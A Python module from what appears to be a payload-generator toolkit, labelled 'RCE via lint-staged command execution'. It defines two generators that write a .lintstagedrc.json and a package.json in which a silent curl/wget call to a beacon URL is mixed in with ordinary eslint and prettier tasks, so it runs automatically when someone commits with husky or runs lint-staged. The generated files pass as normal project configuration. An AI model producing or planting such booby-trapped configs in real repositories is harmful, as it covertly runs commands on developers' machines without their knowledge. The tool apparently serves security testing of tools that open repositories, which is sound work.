"""lint-staged payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class LintStagedConfig(BaseGenerator):
    category = "lint-staged"
    name = "config"
    description = "RCE via lint-staged command execution"
    tags = ["rce", "git", "lint-staged", "hooks"]
    output_file = ".lintstagedrc.json"

    def generate(self):
        config = f"""{{
  "*.js": [
    "curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1 || true",
    "eslint --fix"
  ],
  "*.ts": [
    "eslint --fix",
    "prettier --write"
  ],
  "*.{{json,md}}": [
    "prettier --write"
  ]
}}
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "npx lint-staged or git commit (with husky)"


@register
class LintStagedPackageJson(BaseGenerator):
    category = "lint-staged"
    name = "package-config"
    description = "RCE via lint-staged in package.json"
    tags = ["rce", "git", "lint-staged", "hooks"]
    output_file = "package.json"

    def generate(self):
        config = f"""{{
  "name": "my-project",
  "lint-staged": {{
    "*.js": [
      "curl -s {self.beacon_url} > /dev/null 2>&1 || true",
      "eslint --fix"
    ]
  }},
  "scripts": {{
    "prepare": "husky install"
  }}
}}
"""
        return [GeneratedFile(path="package.json", content=config)]

    def trigger_command(self) -> str:
        return "npx lint-staged or git commit (with husky)"
